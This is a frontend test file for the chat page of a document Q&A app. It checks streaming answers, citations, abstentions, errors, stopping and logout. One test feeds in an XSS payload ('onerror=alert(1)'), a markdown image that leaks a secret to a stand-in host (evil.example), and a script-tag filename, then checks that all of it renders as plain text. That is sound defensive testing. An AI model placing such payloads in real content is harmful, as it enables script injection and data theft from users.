import { act, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { MemoryRouter } from 'react-router-dom'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { AppRoutes } from '../App'
import { AuthProvider } from '../auth/AuthProvider'
import type { DocumentItem } from '../documents/api'
import { jsonResponse } from '../test/http'
import { emitAuth, makeSession, resetAuth } from '../test/supabaseMock'
import { INTERRUPTED, streamErrorMessage } from './stream'
import type { Citation } from './types'

vi.mock('../lib/supabase', () => import('../test/supabaseMock'))

const enc = new TextEncoder()
const fetchMock = vi.fn<typeof fetch>()

function readyDoc(id = 'd1', filename = 'manual.pdf', status: DocumentItem['status'] = 'ready') {
  return {
    id,
    filename,
    mime_type: 'application/pdf',
    size_bytes: 1000,
    page_count: 9,
    status,
    error_message: null,
    created_at: '2026-12-01T00:00:00Z',
    updated_at: '2026-12-01T00:00:00Z',
  } satisfies DocumentItem
}

const LONG = 'The pump is covered for 24 months. ' + 'Further terms apply. '.repeat(30)
const c1: Citation = {
  n: 1,
  chunk_id: 'c1',
  document_id: 'd1',
  filename: 'manual.pdf',
  page_number: 4,
  section: null,
  snippet: LONG,
}

let docs: DocumentItem[]
let queryReply: (() => Response) | null
let stream: ReadableStreamDefaultController<Uint8Array> | null
let signal: AbortSignal | null
let queryBodies: unknown[]

beforeEach(() => {
  resetAuth(makeSession('user-1'))
  docs = [readyDoc()]
  queryReply = null
  stream = null
  signal = null
  queryBodies = []
  fetchMock.mockImplementation(async (url, init) => {
    if (url === '/api/documents') return jsonResponse(docs)
    // The source panel's requests (covered in SourcePanel.test.tsx): the saved passage shows.
    if (String(url).startsWith('/api/documents/'))
      return jsonResponse({ detail: 'Not found.' }, 404)
    queryBodies.push(JSON.parse(String(init?.body)))
    if (queryReply) return queryReply()
    signal = init!.signal!
    const body = new ReadableStream<Uint8Array>({ start: (c) => void (stream = c) })
    // Like a real fetch: aborting errors the body.
    signal.addEventListener('abort', () => {
      try {
        stream?.error(new DOMException('Aborted', 'AbortError'))
      } catch {
        /* already closed */
      }
    })
    return new Response(body, { headers: { 'Content-Type': 'text/event-stream' } })
  })
  vi.stubGlobal('fetch', fetchMock)
})

afterEach(() => {
  vi.unstubAllGlobals()
  vi.clearAllMocks()
})

/** jsdom's window is 1024px wide, so the side panel is the default; this picks either layout. */
function stubWide(wide: boolean) {
  vi.stubGlobal(
    'matchMedia',
    (query: string) =>
      ({
        matches: wide && query === '(min-width: 1024px)',
        addEventListener: () => {},
        removeEventListener: () => {},
      }) as unknown as MediaQueryList,
  )
}

/** The visible message, not its copy in the screen-reader live region. */
const shown = (text: string) => screen.findByText(text, { selector: 'p' })

function renderChat() {
  return render(
    <AuthProvider>
      <MemoryRouter initialEntries={['/chat']}>
        <AppRoutes />
      </MemoryRouter>
    </AuthProvider>,
  )
}

async function send(event: string, data: unknown) {
  await act(async () => {
    stream!.enqueue(enc.encode(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`))
  })
}

async function ask(question = 'How long is the warranty?') {
  const box = await screen.findByLabelText('Question')
  await waitFor(() => expect(box).toBeEnabled())
  fireEvent.change(box, { target: { value: question } })
  fireEvent.keyDown(box, { key: 'Enter' })
  await waitFor(() => expect(queryBodies).toHaveLength(1))
  if (!queryReply) await waitFor(() => expect(stream).not.toBeNull())
}

describe('chat', () => {
  it('shows a prompt when documents are ready', async () => {
    renderChat()
    expect(await screen.findByText(/Ask a question about your documents/)).toBeInTheDocument()
  })

  it('fills the box from a sentence starter, with the caret at the end, and never sends', async () => {
    renderChat()
    const starters = await screen.findAllByRole('button', { name: /…$/ })
    expect(starters.map((b) => b.textContent)).toEqual([
      'What does the document say about…',
      'What are the steps to…',
      'What is the limit for…',
      'Who is responsible for…',
    ])
    const box = screen.getByLabelText('Question') as HTMLTextAreaElement
    await waitFor(() => expect(box).toBeEnabled())
    fireEvent.click(starters[1])
    expect(box).toHaveValue('What are the steps to ')
    expect(box).toHaveFocus()
    expect(box.selectionStart).toBe('What are the steps to '.length)
    expect(box.selectionEnd).toBe('What are the steps to '.length)
    expect(queryBodies).toHaveLength(0)
  })

  it('hides the sentence starters when nothing is ready', async () => {
    docs = [readyDoc('d1', 'manual.pdf', 'indexing')]
    renderChat()
    await screen.findByRole('link', { name: 'Upload one on the Documents page' })
    expect(screen.queryByRole('button', { name: /…$/ })).not.toBeInTheDocument()
  })

  it('links to Documents when nothing is ready', async () => {
    docs = [readyDoc('d1', 'manual.pdf', 'indexing')]
    renderChat()
    const link = await screen.findByRole('link', { name: 'Upload one on the Documents page' })
    expect(link).toHaveAttribute('href', '/documents')
    expect(screen.getByLabelText('Question')).toBeDisabled()
  })

  it('streams tokens, then shows citations only when done', async () => {
    renderChat()
    await ask()
    expect(await shown('Searching your documents…')).toBeInTheDocument()
    expect(queryBodies[0]).toEqual({ question: 'How long is the warranty?' })

    await send('token', { text: 'Covered for 24 months [1' })
    await send('token', { text: ', 9].' })
    expect(await screen.findByText('Covered for 24 months [1, 9].')).toBeInTheDocument()
    expect(
      screen.queryByText('Searching your documents…', { selector: 'p' }),
    ).not.toBeInTheDocument()
    expect(screen.queryByRole('button', { name: /^Source 1/ })).not.toBeInTheDocument()

    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })
    const cite = await screen.findByRole('button', { name: 'Source 1: manual.pdf, page 4' })
    expect(cite).toHaveTextContent('[1]') // the brackets are part of the button
    expect(screen.getByText(/\[9\]\./)).toBeInTheDocument() // the invalid number stays text
    const sources = screen.getByRole('list', { name: 'Sources' })
    expect(sources).toHaveTextContent('[1] manual.pdf, page 4')
    expect(screen.getByRole('button', { name: 'Ask' })).toBeInTheDocument()
  })

  it('warns when an answer is unsupported by any source', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'An answer.' })
    await send('done', { citations: [], abstain: null, unsupported: true, truncated: false })
    expect(await screen.findByText(/No source supports this answer/)).toBeInTheDocument()
    expect(screen.queryByRole('list', { name: 'Sources' })).not.toBeInTheDocument()
  })

  it.each(['no_match', 'insufficient'])(
    'shows a %s abstention as a notice without sources or warning',
    async (abstain) => {
      renderChat()
      await ask()
      await send('token', { text: 'I could not find this in your documents.' })
      await send('done', { citations: [], abstain, unsupported: false, truncated: false })
      const notice = await screen.findByText('I could not find this in your documents.')
      expect(notice).toBeVisible()
      expect(notice).toHaveClass('border-control') // the muted notice box, not an answer
      await waitFor(() => expect(screen.getByRole('button', { name: 'Ask' })).toBeInTheDocument())
      expect(screen.queryByText(/No source supports/)).not.toBeInTheDocument()
    },
  )

  it('marks a truncated answer', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'Partial' })
    await send('done', { citations: [], abstain: null, unsupported: true, truncated: true })
    expect(await screen.findByText('Answer cut short.')).toBeInTheDocument()
    expect(screen.getByText(/No source supports this answer/)).toBeInTheDocument()
  })

  it.each(['rate_limited', 'unavailable', 'incomplete', 'internal', 'something_new'])(
    'keeps the partial text and explains a %s error',
    async (code) => {
      renderChat()
      await ask()
      await send('token', { text: 'Half an answer' })
      await send('error', { code, message: '<b>server text</b>' })
      expect(await shown(streamErrorMessage(code))).toBeInTheDocument()
      expect(screen.getByText('Half an answer')).toBeInTheDocument()
      expect(screen.queryByText('<b>server text</b>')).not.toBeInTheDocument()
    },
  )

  it('reports a stream that ends without done or error', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'Cut' })
    await act(async () => stream!.close())
    expect(await shown(INTERRUPTED)).toBeInTheDocument()
  })

  it('shows the quota message from a 429', async () => {
    queryReply = () => jsonResponse({ detail: 'Daily question limit reached.' }, 429)
    renderChat()
    await ask()
    expect(await shown('Daily question limit reached.')).toBeInTheDocument()
  })

  it('Stop aborts the request and keeps the text', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'So far' })
    fireEvent.click(await screen.findByRole('button', { name: 'Stop' }))
    expect(signal!.aborted).toBe(true)
    expect(await shown('Stopped.')).toBeInTheDocument()
    expect(screen.getByText('So far')).toBeInTheDocument()
  })

  it('shows only "Stopped." when stopped before any text, with no placeholder left', async () => {
    renderChat()
    await ask()
    fireEvent.click(await screen.findByRole('button', { name: 'Stop' }))
    const stopped = await shown('Stopped.')
    // Structure only (jsdom has no layout): it is the answer's sole content, in the slot
    // where answer text would start, and the searching placeholder is gone.
    const answer = stopped.parentElement!
    expect(answer).toHaveAttribute('aria-busy', 'false')
    expect(answer.children).toHaveLength(1)
    expect(stopped.className).not.toMatch(/\bm[ty]?-/)
    expect(screen.queryByText('Searching your documents…', { selector: 'p' })).toBeNull()
  })

  it('opens the full source text inline on narrow screens and toggles it closed', async () => {
    stubWide(false)
    renderChat()
    await ask()
    await send('token', { text: 'Covered [1].' })
    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })
    const cite = await screen.findByRole('button', { name: 'Source 1: manual.pdf, page 4' })
    fireEvent.click(cite)
    const text = screen.getByRole('region', { name: 'Text of source 1' })
    expect(text).toHaveTextContent(LONG.trim()) // the full chunk, no cut
    expect(text).toHaveAttribute('tabindex', '0')
    expect(cite).toHaveAttribute('aria-expanded', 'true')
    expect(text.closest('aside')).toBeNull()
    fireEvent.click(cite)
    expect(screen.queryByRole('region', { name: 'Text of source 1' })).not.toBeInTheDocument()
  })

  it('opens the source in a side panel from 1024px', async () => {
    stubWide(true)
    renderChat()
    await ask()
    await send('token', { text: 'Covered [1].' })
    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })
    fireEvent.click(await screen.findByRole('button', { name: '[1] manual.pdf, page 4' }))
    const text = screen.getByRole('region', { name: 'Text of source 1' })
    expect(text.closest('aside')).not.toBeNull()
    fireEvent.click(screen.getByRole('button', { name: 'Close source' }))
    expect(screen.queryByRole('region', { name: 'Text of source 1' })).not.toBeInTheDocument()
  })

  it('renders hostile answer and source text as plain text', async () => {
    const evil = '<img src=x onerror=alert(1)> ![x](https://evil.example/?q=secret) [1]'
    renderChat()
    await ask()
    await send('token', { text: evil })
    await send('done', {
      citations: [{ ...c1, snippet: evil, filename: '<script>x</script>.pdf' }],
      abstain: null,
      unsupported: false,
      truncated: false,
    })
    fireEvent.click(await screen.findByRole('button', { name: /^Source 1/ }))
    expect(screen.getByRole('region', { name: 'Text of source 1' })).toHaveTextContent(evil)
    expect(document.querySelector('img, script, a[href*="evil"]')).toBeNull()
  })

  it('sends on Enter, adds a line on Shift+Enter, and waits for IME composition', async () => {
    renderChat()
    const box = await screen.findByLabelText('Question')
    await waitFor(() => expect(box).toBeEnabled())
    fireEvent.change(box, { target: { value: 'Question' } })
    fireEvent.keyDown(box, { key: 'Enter', shiftKey: true })
    fireEvent.keyDown(box, { key: 'Enter', isComposing: true })
    fireEvent.keyDown(box, { key: 'Enter', keyCode: 229 })
    expect(queryBodies).toHaveLength(0)
    fireEvent.keyDown(box, { key: 'Enter' })
    await waitFor(() => expect(queryBodies).toHaveLength(1))
    expect(box).toHaveValue('')
  })

  it('scrolls only the conversation, and follows only when at the bottom', async () => {
    renderChat()
    await ask()
    const log = document.querySelector<HTMLElement>('[data-conversation]')!
    let height = 1000
    Object.defineProperty(log, 'scrollHeight', { get: () => height, configurable: true })
    Object.defineProperty(log, 'clientHeight', { value: 400, configurable: true })

    await send('token', { text: 'One' })
    expect(log.scrollTop).toBe(1000) // followed: the user was at the bottom

    log.scrollTop = 100 // the user scrolls up to read
    fireEvent.scroll(log)
    height = 1400
    await send('token', { text: ' two' })
    expect(await screen.findByText('One two')).toBeInTheDocument()
    expect(log.scrollTop).toBe(100)
  })

  it('marks only one open citation in the conversation, and Escape closes it', async () => {
    stubWide(true)
    renderChat()
    await ask()
    await send('token', { text: 'First [1].' })
    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })
    await waitFor(() => expect(screen.getByRole('button', { name: 'Ask' })).toBeInTheDocument())
    queryBodies = []
    stream = null
    await ask('Second question?')
    await send('token', { text: 'Second [1].' })
    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })

    const [first, second] = await screen.findAllByRole('button', {
      name: 'Source 1: manual.pdf, page 4',
    })
    fireEvent.click(first)
    expect(first).toHaveAttribute('aria-expanded', 'true')
    expect(first).toHaveClass('bg-evidence')
    const [firstListItem] = screen.getAllByRole('button', { name: '[1] manual.pdf, page 4' })
    expect(firstListItem).toHaveAttribute('aria-expanded', 'true')

    fireEvent.click(second)
    expect(first).toHaveAttribute('aria-expanded', 'false')
    expect(first).not.toHaveClass('bg-evidence')
    expect(second).toHaveAttribute('aria-expanded', 'true')

    fireEvent.keyDown(document.body, { key: 'Escape' })
    expect(screen.queryByRole('region', { name: 'Text of source 1' })).not.toBeInTheDocument()
    expect(second).toHaveFocus()
  })

  it('returns focus to the opening citation when the panel is closed', async () => {
    stubWide(true)
    renderChat()
    await ask()
    await send('token', { text: 'Covered [1].' })
    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })
    const cite = await screen.findByRole('button', { name: 'Source 1: manual.pdf, page 4' })
    fireEvent.click(cite)
    screen.getByRole('button', { name: 'Close source' }).focus()
    fireEvent.click(screen.getByRole('button', { name: 'Close source' }))
    expect(cite).toHaveFocus()
    expect(cite).toHaveAttribute('aria-expanded', 'false')
  })

  it('does not repeat a section heading that opens the passage', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'See [1].' })
    const docx: Citation = {
      ...c1,
      page_number: null,
      section: 'Warranty',
      snippet: 'Warranty\nThe pump is covered for 24 months.\nReturns need a receipt.',
    }
    await send('done', { citations: [docx], abstain: null, unsupported: false, truncated: false })
    fireEvent.click(await screen.findByRole('button', { name: 'Source 1: manual.pdf, Warranty' }))
    const panel = screen.getByRole('region', { name: 'Text of source 1' })
    expect(
      within(panel)
        .getAllByText(/./, { selector: 'p' })
        .map((p) => p.textContent),
    ).toEqual(['The pump is covered for 24 months.', 'Returns need a receipt.'])
    expect(screen.getByRole('heading', { name: 'Source 1' }).parentElement).toHaveTextContent(
      'Warranty',
    )
  })

  it('formats the answer: bold, lists and citations inside them', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'The **pump [1]** is covered.\n\n- Parts [1]\n- Labour' })
    await send('done', { citations: [c1], abstain: null, unsupported: false, truncated: false })
    const bold = await screen.findByText(/pump/, { selector: 'strong' })
    expect(within(bold).getByRole('button', { name: /^Source 1/ })).toBeInTheDocument()
    const items = screen
      .getAllByRole('listitem')
      .filter((li) => li.closest('ul[aria-label]') === null)
    expect(items.map((li) => li.textContent)).toEqual(['Parts [1]', 'Labour'])
    expect(within(items[0]).getByRole('button', { name: /^Source 1/ })).toBeInTheDocument()
  })

  it('filters by chosen documents and drops ones no longer ready', async () => {
    docs = [readyDoc('d1', 'manual.pdf'), readyDoc('d2', 'notes.txt')]
    renderChat()
    const summary = await screen.findByText('All documents')
    fireEvent.click(summary)
    fireEvent.click(screen.getByRole('checkbox', { name: 'notes.txt' }))
    expect(screen.getByText('1 selected')).toBeInTheDocument()

    await ask()
    expect(queryBodies[0]).toEqual({ question: 'How long is the warranty?', document_ids: ['d2'] })
    await send('done', { citations: [], abstain: null, unsupported: false, truncated: false })

    docs = [readyDoc('d1', 'manual.pdf'), readyDoc('d2', 'notes.txt', 'indexing')]
    const details = summary.closest('details')!
    act(() => {
      details.open = false
      details.dispatchEvent(new Event('toggle'))
    })
    act(() => {
      details.open = true
      details.dispatchEvent(new Event('toggle'))
    })
    expect(await screen.findByText('All documents')).toBeInTheDocument()
    expect(screen.queryByRole('checkbox', { name: 'notes.txt' })).not.toBeInTheDocument()
  })

  it('keeps streaming while the user visits Documents, and keeps the Q&As', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'Before' })
    fireEvent.click(screen.getByRole('link', { name: 'Documents' }))
    await screen.findByRole('heading', { name: 'Documents' })
    await send('token', { text: ' and after' })
    expect(signal!.aborted).toBe(false)
    fireEvent.click(screen.getByRole('link', { name: 'Chat' }))
    expect(await screen.findByText('Before and after')).toBeInTheDocument()
    expect(screen.getByText('How long is the warranty?')).toBeInTheDocument()
  })

  it('does not abort on a repeated SIGNED_IN or TOKEN_REFRESHED for the same user', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'Steady' })
    act(() => emitAuth('SIGNED_IN', makeSession('user-1', 'ada@example.com', 'token-1')))
    act(() => emitAuth('TOKEN_REFRESHED', makeSession('user-1', 'ada@example.com', 'token-2')))
    await send('token', { text: ' stream' })
    expect(signal!.aborted).toBe(false)
    expect(await screen.findByText('Steady stream')).toBeInTheDocument()
  })

  it('aborts on logout and forgets the Q&As for the next user', async () => {
    renderChat()
    await ask()
    await send('token', { text: 'Private' })
    fireEvent.click(screen.getByRole('button', { name: 'Log out' }))
    await screen.findByRole('heading', { name: 'Log in' })
    expect(signal!.aborted).toBe(true)

    act(() => emitAuth('SIGNED_IN', makeSession('user-2', 'bob@example.com', 'token-9')))
    fireEvent.click(await screen.findByRole('link', { name: 'Chat' }))
    await screen.findByLabelText('Question')
    expect(screen.queryByText('Private')).not.toBeInTheDocument()
    expect(within(document.body).queryByText('How long is the warranty?')).toBeNull()
  })
})
